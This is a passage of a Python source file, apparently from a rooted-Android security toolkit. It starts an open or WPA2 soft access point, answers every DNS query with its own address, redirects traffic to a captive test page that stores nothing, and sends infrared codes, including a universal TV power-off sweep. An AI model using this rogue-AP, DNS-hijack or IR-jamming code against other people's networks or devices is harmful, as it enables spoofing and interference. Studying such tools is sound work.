</style></head><body><div class=card>
<div class=sig>~</div>
<h1>%s</h1>
<p>You are connected to a <b>test access point</b> run from this device. No login, password
or personal data is collected by this page.</p>
<button onclick="window.location.href='/portal'">Continue</button>
<div class=foot>portal address: <a href="http://%s/">%s</a></div>
</div></body></html>""" % (ssid, ssid, ip, ip)


def _softap_server(ip, ssid, port=80, emit=None):
    page = _softap_page(ssid, ip).encode()

    class Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a):
            return

        def do_GET(self):
            path = self.path.split("?", 1)[0]
            if emit:
                try:
                    _hit(emit, "portal %-15s %s" % (self.client_address[0], path[:60]))
                except Exception:
                    pass
            if path in ("/generate_204", "/gen_204"):
                self.send_response(302)
                self.send_header("Location", "http://%s/" % ip)
                self.end_headers()
                return
            if path == "/favicon.ico":
                self.send_response(204)
                self.end_headers()
                return
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)

        def do_POST(self):
            # never parse a body; this demo collects nothing
            self.send_response(302)
            self.send_header("Location", "http://%s/" % ip)
            self.end_headers()

    httpd = http.server.ThreadingHTTPServer(("0.0.0.0", port), Handler)
    httpd.daemon_threads = True
    return httpd


def _dns_reply(query, ip):
    if len(query) < 12:
        return None
    qd = struct.unpack("!H", query[4:6])[0]
    if qd < 1:
        return None
    name, off = _dns_read_name(query, 12)
    if off + 4 > len(query):
        return None
    qtype, qclass = struct.unpack("!HH", query[off:off + 4])
    qend = off + 4
    question = query[12:qend]
    if qtype != 1:
        header = query[:2] + struct.pack("!HHHHH", 0x8180, 1, 0, 0, 0)
        return header + question
    header = query[:2] + struct.pack("!HHHHH", 0x8180, 1, 1, 0, 0)
    answer = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 30, 4) + socket.inet_aton(ip)
    return header + question + answer


def _dns_serve(sock, ip, stop_event, emit):
    sock.settimeout(1.0)
    seen = set()
    while not stop_event.is_set():
        try:
            data, addr = sock.recvfrom(1500)
        except socket.timeout:
            continue
        except Exception:
            break
        try:
            name, _ = _dns_read_name(data, 12)
        except Exception:
            name = "?"
        if name and name not in seen:
            seen.add(name)
            _hit(emit, "dns %-15s -> %s" % (name[:40], addr[0]))
        resp = _dns_reply(data, ip)
        if resp:
            try:
                sock.sendto(resp, addr)
            except Exception:
                pass
    try:
        sock.close()
    except Exception:
        pass


def _find_ap_iface(before):
    for _ in range(30):
        now = _ifaces()
        new = now - before
        cands = [i for i in new if i.startswith(("ap", "wlan", "swlan")) and not i.startswith("p2p")]
        if cands:
            for name in sorted(cands, key=lambda x: (not x.startswith("ap"), x)):
                if _iface_ip(name) or name.startswith("ap"):
                    return name
        rc, out, _ = _run_sh("dumpsys wifi", root=True, timeout=15)
        m = re.search(r"SoftApManager\{[^}]*?iface=(\w+)", out or "")
        if not m:
            m = re.search(r"mIface='(\w+)'", out or "")
        if m and m.group(1) in now:
            return m.group(1)
        for name in ("ap0", "wlan1", "wlan2"):
            if name in now and name not in before:
                return name
        time.sleep(0.5)
    return None


def _softap_cleanup(state, emit, quiet=False):
    try:
        for rule in reversed(state.get("rules") or []):
            try:
                table, chain, spec = rule
                _run_sh("iptables -t %s -D %s %s 2>/dev/null" % (table, chain, spec),
                        root=True, timeout=8)
            except Exception:
                pass
        pid = state.get("dhcp_pid")
        if pid:
            _run_sh("kill %s 2>/dev/null" % pid, root=True, timeout=8)
        if state.get("assigned_ip") and state.get("iface") and state.get("ip"):
            _run_sh("ip addr del %s/24 dev %s 2>/dev/null" % (state["ip"], state["iface"]),
                    root=True, timeout=8)
    finally:
        _run_sh("cmd wifi stop-softap", root=True, timeout=20)
        for p in (_SOFTAP_STATE, _SOFTAP_PID, _SOFTAP_STOP):
            try:
                os.remove(p)
            except Exception:
                pass
    if not quiet:
        emit("soft ap stopped, DHCP/portal redirects removed", "ok")


def _softap_stop(emit):
    state = None
    if os.path.exists(_SOFTAP_STATE):
        try:
            with open(_SOFTAP_STATE) as f:
                state = json.load(f)
        except Exception:
            state = {}
    open(_SOFTAP_STOP, "a").close()
    # let the running session notice the stop file and clean itself up
    for _ in range(24):
        if not os.path.exists(_SOFTAP_STATE):
            break
        time.sleep(0.25)
    if os.path.exists(_SOFTAP_STATE):
        _softap_cleanup(state or {}, emit)
    elif state is not None:
        emit("soft ap stopped", "ok")
    else:
        try:
            os.remove(_SOFTAP_STOP)
        except Exception:
            pass
        emit("no active soft ap", "info")


def _softap_status(emit):
    if not os.path.exists(_SOFTAP_STATE):
        emit("soft ap is not running", "info")
        return
    try:
        with open(_SOFTAP_STATE) as f:
            state = json.load(f)
    except Exception as e:
        emit("state unreadable: %s" % e, "err")
        return
    for k in ("ssid", "iface", "ip", "security", "band", "http_port", "dns_port", "started"):
        emit("%-10s %s" % (k, state.get(k)), "ok")
    iface = state.get("iface")
    if iface:
        rc, out, _ = _run_sh("ip -o -4 addr show dev %s" % iface, root=True, timeout=8)
        for line in (out or "").splitlines():
            emit(line, "info")
        rc, out, _ = _run_sh("ip neigh show dev %s" % iface, root=True, timeout=8)
        for line in (out or "").splitlines():
            emit(line, "out")
    rc, out, _ = _run_sh("tail -n 10 %s" % _SOFTAP_HITS, timeout=6)
    if out.strip():
        emit("--- recent hits (softap_hits.log) ---", "info")
        for line in out.splitlines():
            emit(line, "out")


def _softap_probe(emit):
    emit("soft ap capability probe", "info")
    rc, out, _ = _run_sh("dumpsys wifi", root=True, timeout=20)
    ap_sta = "WIFI_FEATURE_AP_STA" in (out or "")
    emit("AP+STA concurrency: %s" % ("supported" if ap_sta else "not advertised"),
         "ok" if ap_sta else "info")
    emit("DHCP port 67 busy: %s" % ("yes" if _udp_in_use(67) else "no"), "info")
    emit("DNS port 53 busy: %s" % ("yes" if _udp_in_use(53) else "no"), "info")
    emit("driver start command: cmd wifi start-softap", "info")


def t_softap(cfg, emit):
    action = (cfg.get("action", "start") or "start").strip().lower()
    if action == "status":
        _softap_status(emit)
        return
    if action == "probe":
        _softap_probe(emit)
        return
    if action == "stop":
        if not _need_root("softap", cfg, emit):
            return
        _softap_stop(emit)
        return
    if action != "start":
        emit("action must be start/stop/status/probe", "err")
        return
    if not _need_root("softap", cfg, emit):
        return
    ssid = cfg.get("ssid", "").strip() or "CyberKit_Test"
    password = cfg.get("pass", "").strip()
    band = (cfg.get("band", "2") or "2").strip()
    seconds = _intval(cfg, "seconds", 600, 30, 7200)
    if password and len(password) < 8:
        emit("wpa2 passphrase needs at least 8 characters", "err")
        return
    if band not in ("2", "5", "6", "any"):
        band = "2"
    os.makedirs(_SOFTAP_DIR, exist_ok=True)
    for p in (_SOFTAP_STOP, _SOFTAP_PID):
        try:
            os.remove(p)
        except Exception:
            pass
    if os.path.exists(_SOFTAP_STATE):
        emit("previous session found - stopping it first", "info")
        try:
            with open(_SOFTAP_STATE) as f:
                _softap_cleanup(json.load(f), emit, quiet=True)
        except Exception:
            pass
    sec = "wpa2" if password else "open"
    before = _ifaces()
    cmd = "cmd wifi start-softap %s %s %s -b %s" % (shlex.quote(ssid), sec, shlex.quote(password), band)
    emit("starting visible access point '%s' (%s, band %s)" % (ssid, sec, band), "info")
    rc, out, err = _run_sh(cmd, root=True, timeout=45)
    if rc != 0:
        emit("start-softap failed: %s" % ((err or out or "rc=%d" % rc).splitlines()[-1]), "err")
        _run_sh("cmd wifi stop-softap", root=True, timeout=20)
        return
    iface = _find_ap_iface(before)
    if not iface:
        emit("access point did not report an interface", "err")
        _run_sh("cmd wifi stop-softap", root=True, timeout=20)
        return
    _run_sh("ip link set %s up" % iface, root=True, timeout=8)
    ip = _iface_ip(iface)
    assigned = False
    if not ip:
        ip = "192.168.50.1"
        rc, out, err = _run_sh("ip addr add %s/24 dev %s" % (ip, iface), root=True, timeout=8)
        if rc != 0:
            emit("address assignment failed: %s" % err, "err")
            _run_sh("cmd wifi stop-softap", root=True, timeout=20)
            return
        assigned = True
    base = ip.rsplit(".", 1)[0]
    emit("ap interface %s at %s - visible to nearby devices now" % (iface, ip), "ok")

    rules = []
    dhcp_pid = ""
    if _udp_in_use(67):
        emit("DHCP: using Android tethering server", "ok")
    else:
        dhcp = ("dnsmasq --port=0 --interface=%s --bind-interfaces --dhcp-range=%s.10,%s.200,255.255.255.0,12h "
                "--dhcp-option=3,%s --dhcp-option=6,%s --dhcp-authoritative --no-hosts --no-resolv "
                "--user=root --group=root --dhcp-leasefile=%s --pid-file=%s"
                % (iface, base, base, ip, ip, _SOFTAP_LEASES, _SOFTAP_PID))
        rc, out, err = _run_sh("setsid %s >%s 2>&1 & echo $!" % (dhcp, _SOFTAP_LOG),
                               root=True, timeout=15)
        time.sleep(1.0)
        try:
            with open(_SOFTAP_PID) as f:
                dhcp_pid = f.read().strip()
        except Exception:
            dhcp_pid = (out or "").strip().splitlines()[-1] if out else ""
        if dhcp_pid:
            emit("DHCP: dnsmasq started (range %s.10-%s.200)" % (base, base), "ok")
        else:
            emit("DHCP: no server started; clients may not get an address", "err")

    dns_sock = None
    dns_port = None
    for port in (15353, 15354, 15355, 53):
        dns_sock = _bind_udp(port)
        if dns_sock:
            dns_port = port
            break
    stop_event = threading.Event()
    if dns_sock:
        if dns_port != 53:
            spec = "-i %s -p udp --dport 53 -j REDIRECT --to-ports %d" % (iface, dns_port)
            rc, out, err = _run_sh("iptables -t nat -I PREROUTING %s" % spec, root=True, timeout=8)
            if rc == 0:
                rules.append(["nat", "PREROUTING", spec])
            else:
                emit("DNS redirect failed: %s" % (err or out), "err")
        threading.Thread(target=_dns_serve, args=(dns_sock, ip, stop_event, emit), daemon=True).start()
        emit("DNS: captive resolver on port %d" % dns_port, "ok")
    else:
        emit("DNS: no free port; the portal may not open automatically", "err")

    srv = None
    http_port = None
    for port in (80, 8080, 8081, 8082, 8000):
        try:
            srv = _softap_server(ip, ssid, port=port, emit=emit)
            http_port = port
            break
        except OSError:
            continue
    if not srv:
        emit("HTTP: no free port for the portal", "err")
        stop_event.set()
        state = {"iface": iface, "ip": ip, "assigned_ip": assigned,
                 "dhcp_pid": dhcp_pid, "ssid": ssid, "rules": rules}
        _softap_cleanup(state, emit)
        return
    spec = "-i %s -p tcp --dport 80 -j REDIRECT --to-ports %d" % (iface, http_port)
    rc, out, err = _run_sh("iptables -t nat -I PREROUTING %s" % spec, root=True, timeout=8)
    if rc == 0:
        rules.append(["nat", "PREROUTING", spec])
    else:
        emit("HTTP redirect failed: %s" % (err or out), "err")
    spec = "-i %s -j ACCEPT" % iface
    rc, out, err = _run_sh("iptables -I INPUT %s" % spec, root=True, timeout=8)
    if rc == 0:
        rules.append(["filter", "INPUT", spec])

    state = {"ssid": ssid, "iface": iface, "ip": ip, "security": sec, "band": band,
             "dhcp_pid": dhcp_pid, "http_port": http_port, "dns_port": dns_port,
             "assigned_ip": assigned, "rules": rules, "started": time.time()}
    with open(_SOFTAP_STATE, "w") as f:
        json.dump(state, f)
    threading.Thread(target=srv.serve_forever, daemon=True).start()

    emit("AP LIVE: ssid='%s'  %s  band %s" % (ssid, sec, band), "ok")
    if password:
        emit("password: %s" % password, "info")
    emit("interface %s  ip %s  -> now in nearby WiFi lists" % (iface, ip), "ok")
    emit("connect from any phone/laptop, then open http://%s/" % ip, "ok")
    emit("note: android hides its own AP from its own scan; check from a second device", "info")
    emit("captive DNS + HTTP redirect armed (test page, stores no credentials)", "info")
    emit("hits log: %s" % _SOFTAP_HITS, "info")
    if http_port != 80:
        emit("note: portal is on port %d because port 80 was busy" % http_port, "info")

    end = time.time() + seconds
    known = set()
    try:
        while time.time() < end and not os.path.exists(_SOFTAP_STOP):
            now = _ifaces()
            if iface not in now:
                emit("access point interface disappeared (Android stopped it)", "err")
                break
            rc, out, _ = _run_sh("ip neigh show dev %s" % iface, root=True, timeout=6)
            for line in (out or "").splitlines():
                parts = line.split()
                if len(parts) < 3 or "FAILED" in parts:
                    continue
                ipc = parts[0]
                mac = "?"
                if "lladdr" in parts:
                    i = parts.index("lladdr")
                    if i + 1 < len(parts):
                        mac = parts[i + 1]
                if ipc not in known:
                    known.add(ipc)
                    _hit(emit, "client joined: %-15s %s" % (ipc, mac))
            time.sleep(3)
    finally:
        stop_event.set()
        try:
            srv.shutdown()
            srv.server_close()
        except Exception:
            pass
        _softap_cleanup(state, emit)


# --------------------------------------------------------------------------------------
# v3.3 — flipper suite: IR blaster, sub-ghz, 125khz rfid, nfc, ibutton, badusb, gpio
# --------------------------------------------------------------------------------------
_FLIP_DIR = os.path.dirname(os.path.abspath(__file__))
_FLIP_IR_DIR = os.path.join(_FLIP_DIR, "ir")
_FLIP_SUB_DIR = os.path.join(_FLIP_DIR, "subghz")
_FLIP_NFC_DIR = os.path.join(_FLIP_DIR, "nfc")
_FLIP_BADUSB_DIR = os.path.join(_FLIP_DIR, "badusb")
_FLIP_IR_DEV = "/dev/lirc0"


def _flip_float(cfg, key, default, lo, hi):
    try:
        v = float(str(cfg.get(key, default)).strip() or default)
    except Exception:
        v = default
    return max(lo, min(hi, v))


def _flip_path(value, default_dir, default_name):
    v = (value or "").strip()
    if not v:
        return os.path.join(default_dir, default_name) if default_name else default_dir
    return os.path.expanduser(v)


def _flip_hexbytes(text):
    return bytes(int(x, 16) for x in re.findall(r"[0-9a-fA-F]{2}", text or ""))


def _flip_hx(data):
    return " ".join("%02X" % b for b in data)


def _flip_read(path):
    with open(path, "r", encoding="utf-8", errors="replace") as f:
        return f.read()


def _flip_write(path, text):
    parent = os.path.dirname(os.path.abspath(path))
    if parent:
        os.makedirs(parent, exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        f.write(text)


def _flip_num(text):
    s = (text or "").strip()
    if not s:
        return 0
    if re.search(r"\s", s):
        return int.from_bytes(_flip_hexbytes(s), "little")
    try:
        return int(s, 0)
    except Exception:
        try:
            return int(s, 16)
        except Exception:
            return 0


# --------------------------------------------------------------------------------------
# infrared — real transmit through /dev/lirc0 (the phone has an MTK PWM IR LED)
# --------------------------------------------------------------------------------------
_LIRC_GET_FEATURES = 0x80046900
_LIRC_GET_SEND_MODE = 0x80046901
_LIRC_SET_SEND_MODE = 0x40046911
_LIRC_SET_SEND_CARRIER = 0x40046913
_LIRC_SET_SEND_DUTY_CYCLE = 0x40046915
_LIRC_MODE_PULSE = 0x0002


def _lirc_ioctl(fd, req, value):
    import fcntl
    fcntl.ioctl(fd, req, struct.pack("I", int(value)))


def _ir_send_service(durations, carrier=38000):
    """transmit through the android consumer_ir HAL; this is the path IR apps use."""
    args = ["service", "call", "consumer_ir", "2", "s16", "ai.antigem",
            "i32", str(int(carrier)), "i32", str(len(durations))]
    for d in durations:
        args += ["i32", str(int(d))]
    cmd = " ".join(shlex.quote(a) for a in args)
    rc, out, err = _run_sh(cmd, root=True, timeout=60)
    text = (out or "") + (err or "")
    if rc == 0 and "Exception" not in text and "denied" not in text.lower():
        return True
    return False


def _ir_send_raw(durations, carrier=38000, duty=33):
    import array
    clean = [max(1, int(round(d))) for d in durations if int(round(d)) > 0]
    if not clean:
        raise OSError("empty ir frame")
    if _ir_send_service(clean, carrier):
        return
    # fallback for kernels whose lirc driver accepts pulse writes
    fd = os.open(_FLIP_IR_DEV, os.O_RDWR)
    try:
        _lirc_ioctl(fd, _LIRC_SET_SEND_MODE, _LIRC_MODE_PULSE)
        try:
            _lirc_ioctl(fd, _LIRC_SET_SEND_CARRIER, int(carrier))
        except OSError:
            pass
        try:
            _lirc_ioctl(fd, _LIRC_SET_SEND_DUTY_CYCLE, max(1, min(99, int(duty))))
        except OSError:
            pass
        buf = array.array("I", clean + [0])
        view = memoryview(buf.tobytes())
        while view:
            n = os.write(fd, view)
            view = view[n:]
    finally:
        os.close(fd)


def _ir_nec_frame(addr, cmd, ext=False):
    if ext:
        bits = [(addr >> i) & 1 for i in range(16)]
    else:
        a = addr & 0xFF
        bits = [(a >> i) & 1 for i in range(8)] + [((~a) >> i) & 1 for i in range(8)]
    c = cmd & 0xFF
    bits += [(c >> i) & 1 for i in range(8)] + [((~c) >> i) & 1 for i in range(8)]
    out = [9000, 4500]
    for b in bits:
        out += [560, 1690 if b else 560]
    out.append(560)
    return out


def _ir_samsung_frame(addr, cmd):
    bits = [(addr >> i) & 1 for i in range(16)]
    c = cmd & 0xFF
    bits += [(c >> i) & 1 for i in range(8)] + [((~c) >> i) & 1 for i in range(8)]
    out = [4500, 4500]
    for b in bits:
        out += [560, 1690 if b else 560]
    out.append(560)
    return out


def _ir_sirc_frame(addr, cmd, variant="SIRC"):
    bits = [(cmd >> i) & 1 for i in range(7)]
    addr_bits = 5 if variant in ("SIRC", "SIRC20") else 8
    bits += [(addr >> i) & 1 for i in range(addr_bits)]
    if variant == "SIRC20":
        ext = (addr >> 5) & 0xFF
        bits += [(ext >> i) & 1 for i in range(8)]
    out = [2400, 600]
    for b in bits:
        out += [600, 1200 if b else 600]
    out.append(600)
    return out


def _ir_jvc_frame(addr, cmd):
    bits = [(addr >> i) & 1 for i in range(8)] + [(cmd >> i) & 1 for i in range(8)]
    out = [8400, 4200]
    for b in bits:
        out += [525, 1575 if b else 525]
    out.append(525)
    return out


def _ir_rc5_frame(addr, cmd, toggle=0):
    bits = [1, 1, toggle & 1]
    bits += [(addr >> i) & 1 for i in range(5)]
    bits += [(cmd >> i) & 1 for i in range(6)]
    levels = []
    for b in bits:
        levels += [0, 1] if b else [1, 0]
    runs = []
    cur = levels[0]
    n = 1
    for lv in levels[1:]:
        if lv == cur:
            n += 1
        else:
            runs.append((cur, n))
            cur = lv
            n = 1
    runs.append((cur, n))
    if runs and runs[0][0] == 0:
        runs = runs[1:]
    return [n * 889 for _, n in runs]


def _ir_repeat(frame, repeats, gap=40000):
    out = list(frame)
    for _ in range(max(1, repeats) - 1):
        out += [gap]
        out += frame
    return out


def _ir_encode(protocol, addr, cmd, repeats=1):
    p = re.sub(r"[^a-z0-9]", "", (protocol or "").lower())
    if p in ("nec", "necx"):
        return _ir_repeat(_ir_nec_frame(addr, cmd, False), repeats), 38000
    if p in ("necext", "necextended"):
        return _ir_repeat(_ir_nec_frame(addr, cmd, True), repeats), 38000
    if p in ("samsung", "samsung32"):
        return _ir_repeat(_ir_samsung_frame(addr, cmd), repeats), 38000
    if p in ("sirc", "sony"):
        return _ir_repeat(_ir_sirc_frame(addr, cmd, "SIRC"), repeats), 40000
    if p in ("sirc15",):
        return _ir_repeat(_ir_sirc_frame(addr, cmd, "SIRC15"), repeats), 40000
    if p in ("sirc20",):
        return _ir_repeat(_ir_sirc_frame(addr, cmd, "SIRC20"), repeats), 40000
    if p == "jvc":
        return _ir_repeat(_ir_jvc_frame(addr, cmd), repeats), 38000
    if p == "rc5":
        return _ir_repeat(_ir_rc5_frame(addr, cmd), repeats), 36000
    return None, None


def _ir_parse_text(text):
    entries = []
    cur = {}
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            if cur:
                entries.append(cur)
                cur = {}
            continue
        if ":" in line:
            k, v = line.split(":", 1)
            cur[k.strip().lower()] = v.strip()
    if cur:
        entries.append(cur)
    return [e for e in entries if e.get("name") or e.get("type")]


def _ir_entry_frame(entry, repeats):
    typ = (entry.get("type") or "").strip().lower()
    if typ == "raw":
        freq = 38000
        try:
            freq = int(entry.get("frequency", "38000"))
        except Exception:
            pass
        data = [int(x) for x in re.findall(r"-?\d+", entry.get("data", ""))]
        data = [abs(x) for x in data if abs(x) > 0]
        return data, freq
    proto = entry.get("protocol", "")
    addr = _flip_num(entry.get("address", "0"))
    cmd = _flip_num(entry.get("command", "0"))
    frame, carrier = _ir_encode(proto, addr, cmd, repeats)
    return frame, carrier


_IR_BRANDS = {
    "samsung": ("Samsung32", 0x07, {
        "power": 0x02, "on": 0x02, "off": 0x02, "source": 0x01, "input": 0x01,
        "volup": 0x07, "vol_up": 0x07, "voldown": 0x0B, "vol_dn": 0x0B, "mute": 0x0F,
        "chup": 0x12, "ch_next": 0x12, "chdown": 0x10, "ch_prev": 0x10,
        "up": 0x60, "down": 0x61, "left": 0x65, "right": 0x62, "ok": 0x68, "enter": 0x68,
        "back": 0x58, "menu": 0x1A, "home": 0x79, "play": 0x47, "pause": 0x4A,
    }),
    "lg": ("NEC", 0x04, {
        "power": 0x08, "on": 0x08, "off": 0x08, "input": 0x0B, "source": 0x0B,
        "volup": 0x02, "vol_up": 0x02, "voldown": 0x03, "vol_dn": 0x03, "mute": 0x09,
        "chup": 0x00, "ch_next": 0x00, "chdown": 0x01, "ch_prev": 0x01,
        "up": 0x40, "down": 0x41, "left": 0x07, "right": 0x06, "ok": 0x44, "enter": 0x44,
        "back": 0x28, "home": 0x43, "menu": 0x43,
    }),
    "sony": ("SIRC", 0x01, {
        "power": 0x15, "on": 0x15, "off": 0x15, "input": 0x25, "source": 0x25,
        "volup": 0x12, "vol_up": 0x12, "voldown": 0x13, "vol_dn": 0x13, "mute": 0x14,
        "chup": 0x10, "ch_next": 0x10, "chdown": 0x11, "ch_prev": 0x11,
        "up": 0x74, "down": 0x75, "left": 0x34, "right": 0x33, "ok": 0x65, "enter": 0x65,
        "back": 0x63, "home": 0x60, "menu": 0x60,
    }),
}

# universal power sweep, extracted from the bundled Flipper Zero tv.ir database
_IR_POWER_CODES = [
    ('SIRC', '01 00 00 00', '15 00 00 00'),
    ('SIRC', '10 00 00 00', '15 00 00 00'),
    ('NEC', '08 00 00 00', '05 00 00 00'),
    ('NECext', '00 DF 00 00', '1C 00 00 00'),
    ('Samsung32', '0E 00 00 00', '0C 00 00 00'),
    ('RC6', '00 00 00 00', '0C 00 00 00'),
    ('Samsung32', '07 00 00 00', '02 00 00 00'),
    ('Samsung32', '07 00 00 00', 'E6 00 00 00'),
    ('NEC', '50 00 00 00', '17 00 00 00'),
    ('NEC', '40 00 00 00', '12 00 00 00'),
    ('NECext', '31 49 00 00', '63 00 00 00'),
    ('NEC', 'AA 00 00 00', '1C 00 00 00'),
    ('NEC', '38 00 00 00', '1C 00 00 00'),
    ('NECext', '83 7A 00 00', '08 00 00 00'),
    ('NEC', '53 00 00 00', '17 00 00 00'),
    ('NECext', '18 18 00 00', 'C0 00 00 00'),
    ('NEC', '38 00 00 00', '10 00 00 00'),
    ('NEC', 'AA 00 00 00', 'C5 00 00 00'),
    ('NEC', '04 00 00 00', '08 00 00 00'),
    ('NEC', '18 00 00 00', '08 00 00 00'),
    ('NEC', '71 00 00 00', '08 00 00 00'),
    ('NECext', '80 6F 00 00', '0A 00 00 00'),
    ('NEC', '48 00 00 00', '00 00 00 00'),
    ('NECext', '80 7B 00 00', '13 00 00 00'),
    ('NECext', '80 7E 00 00', '18 00 00 00'),
    ('NEC', '50 00 00 00', '08 00 00 00'),
    ('NECext', '80 75 00 00', '0A 00 00 00'),
    ('NECext', '80 57 00 00', '0A 00 00 00'),
    ('Samsung32', '0B 00 00 00', '0A 00 00 00'),
    ('NEC', 'AA 00 00 00', '1B 00 00 00'),
    ('NECext', '85 46 00 00', '12 00 00 00'),
    ('Samsung32', '05 00 00 00', '02 00 00 00'),
    ('Samsung32', '08 00 00 00', '0F 00 00 00'),
    ('NEC', '00 00 00 00', '01 00 00 00'),
    ('Kaseikyo', '80 02 20 00', 'D0 03 00 00'),
    ('RC5', '00 00 00 00', '0C 00 00 00'),
    ('NEC42', '7B 00 00 00', '00 00 00 00'),
    ('RC5', '00 00 00 00', '20 00 00 00'),
    ('NECext', '80 63 00 00', '0F 15 00 00'),
    ('NECext', '80 64 00 00', '49 08 00 00'),
    ('RC5', '02 00 00 00', '0C 00 00 00'),
    ('NEC', '71 00 00 00', '4A 00 00 00'),
    ('NEC', '60 00 00 00', '03 00 00 00'),
    ('NEC', '60 00 00 00', '00 00 00 00'),
    ('NEC', '42 00 00 00', '01 00 00 00'),
    ('NECext', '50 AD 00 00', '00 00 00 00'),
    ('NECext', '50 AD 00 00', '02 00 00 00'),
    ('NEC', '50 00 00 00', '3F 00 00 00'),
    ('Samsung32', '06 00 00 00', '0F 00 00 00'),
    ('NEC', '08 00 00 00', '12 00 00 00'),
    ('Samsung32', '08 00 00 00', '0B 00 00 00'),
    ('NECext', '83 55 00 00', 'C2 00 00 00'),
    ('NEC', '00 00 00 00', '51 00 00 00'),
    ('NECext', '00 BD 00 00', '01 00 00 00'),
    ('Samsung32', '00 00 00 00', '0F 00 00 00'),
    ('Samsung32', '16 00 00 00', '0F 00 00 00'),
    ('NEC', '01 00 00 00', '01 00 00 00'),
    ('NECext', '80 68 00 00', '49 00 00 00'),
    ('NECext', '86 02 00 00', '49 00 00 00'),
    ('NECext', '87 22 00 00', 'E0 1F 00 00'),
    ('NEC42', '1C 01 00 00', '12 00 00 00'),
    ('NEC', '38 00 00 00', '12 00 00 00'),
    ('NECext', '18 18 00 00', 'C0 3F 00 00'),
    ('SIRC', '01 00 00 00', '2F 00 00 00'),
    ('RC5', '00 00 00 00', '26 00 00 00'),
    ('NEC', '15 00 00 00', '12 00 00 00'),
    ('NEC', '10 00 00 00', 'EF 00 00 00'),
    ('NEC', 'C4 00 00 00', '18 00 00 00'),
    ('NEC', '37 00 00 00', '12 00 00 00'),
    ('NEC', '6D 00 00 00', '14 00 00 00'),
    ('NEC', '20 00 00 00', '11 00 00 00'),
    ('NEC', 'A0 00 00 00', '0B 00 00 00'),
    ('NEC', '28 00 00 00', '0B 00 00 00'),
    ('NEC', 'FF 00 00 00', '3F 00 00 00'),
    ('NEC', '00 00 00 00', '0B 00 00 00'),
    ('NEC', 'AA 00 00 00', '80 00 00 00'),
    ('NEC', '51 00 00 00', '08 00 00 00'),
    ('NEC', '6E 00 00 00', '14 00 00 00'),
    ('RC5', '07 00 00 00', '0C 00 00 00'),
    ('NEC', 'AA 00 00 00', 'A7 00 00 00'),
    ('Kaseikyo', '90 02 20 00', 'D0 03 00 00'),
    ('NECext', '10 2D 00 00', '1F E0 00 00'),
    ('RC5', '05 00 00 00', '0C 00 00 00'),
    ('RC5', '03 00 00 00', '0C 00 00 00'),
    ('NECext', '12 FF 00 00', '0E F1 00 00'),
    ('NEC', '83 00 00 00', 'FF 00 00 00'),
    ('NEC', '83 00 00 00', '08 00 00 00'),
    ('RC5', '01 00 00 00', '0C 00 00 00'),
    ('RCA', '0F 00 00 00', '54 00 00 00'),
    ('NEC', '40 00 00 00', '0B 00 00 00'),
    ('NECext', '01 72 00 00', '1E E1 00 00'),
    ('NEC', '01 00 00 00', '18 00 00 00'),
    ('NECext', '84 E0 00 00', '20 DF 00 00'),
    ('NECext', 'EA C7 00 00', '17 E8 00 00'),
    ('NECext', '72 DD 00 00', '0E F1 00 00'),
    ('NECext', '00 BF 00 00', '0D F2 00 00'),
    ('NECext', '00 7F 00 00', '1E E1 00 00'),
    ('NECext', '02 7D 00 00', '46 B9 00 00'),
    ('NEC', '01 00 00 00', '40 00 00 00'),
    ('NECext', '00 7F 00 00', '0A F5 00 00'),
    ('NEC', '01 00 00 00', '10 00 00 00'),
    ('NECext', '00 DF 00 00', '1C E3 00 00'),
    ('NECext', '00 BF 00 00', '03 FC 00 00'),
    ('NECext', 'A0 B7 00 00', 'E9 16 00 00'),
    ('NECext', 'BA A0 00 00', '4C B3 00 00'),
    ('NEC', '08 00 00 00', 'D7 00 00 00'),
    ('NEC', '04 00 00 00', '40 00 00 00'),
    ('NEC', '20 00 00 00', '52 00 00 00'),
    ('NEC', '80 00 00 00', '82 00 00 00'),
    ('NECext', '86 05 00 00', '0F F0 00 00'),
    ('NECext', '40 40 00 00', '0A F5 00 00'),
    ('NECext', '00 7F 00 00', '15 EA 00 00'),
    ('NEC', '6E 00 00 00', '02 00 00 00'),
    ('NECext', '64 46 00 00', '5D A2 00 00'),
    ('NEC', '00 00 00 00', '1A 00 00 00'),
    ('NEC', '80 00 00 00', '12 00 00 00'),
    ('NECext', '01 3E 00 00', '0A F5 00 00'),
    ('NECext', '04 F4 00 00', '08 F7 00 00'),
    ('NECext', '69 69 00 00', '01 FE 00 00'),
    ('NECext', '85 7C 00 00', '80 7F 00 00'),
    ('NECext', '00 BF 00 00', '00 FF 00 00'),
    ('NEC', 'A0 00 00 00', '5F 00 00 00'),
    ('Samsung32', '17 00 00 00', '14 00 00 00'),
    ('NEC', '19 00 00 00', '18 00 00 00'),
    ('NECext', '00 FB 00 00', '0A F5 00 00'),
    ('NEC', '38 00 00 00', '01 00 00 00'),
    ('Samsung32', '3E 00 00 00', '0C 00 00 00'),
    ('NECext', '00 BD 00 00', '01 FE 00 00'),
    ('Pioneer', 'AA 00 00 00', '1C 00 00 00'),
    ('Samsung32', '07 00 00 00', '98 00 00 00'),
    ('NECext', '00 F7 00 00', '0C F3 00 00'),
    ('NECext', '72 DD 00 00', '10 EF 00 00'),
    ('SIRC', '01 00 00 00', '2E 00 00 00'),
    ('NEC', 'A0 00 00 00', '1C 00 00 00'),
    ('NECext', 'EA C7 00 00', '97 68 00 00'),
    ('NECext', 'AD ED 00 00', 'B5 4A 00 00'),
    ('NEC', '01 00 00 00', '1C 00 00 00'),
]


def _ir_preset(brand, button):
    b = (brand or "").strip().lower()
    if b not in _IR_BRANDS:
        return None
    proto, addr, keys = _IR_BRANDS[b]
    key = (button or "").strip().lower().replace(" ", "_").replace("-", "_")
    if key not in keys:
        return None
    return proto, addr, keys[key]


def _ir_probe(emit):
    if not os.path.exists(_FLIP_IR_DEV):
        emit("%s not present - no IR transmitter" % _FLIP_IR_DEV, "err")
        return
    drv = "?"
    try:
        with open("/sys/class/rc/rc0/device/uevent") as f:
            m = re.search(r"DRIVER=(.+)", f.read())
            if m:
                drv = m.group(1).strip()
    except Exception:
        pass
    emit("ir device  %s  driver %s" % (_FLIP_IR_DEV, drv), "ok")
    rc, out, _ = _run_sh("service call consumer_ir 1", root=True, timeout=10)
    hal = "00000001" in (out or "")
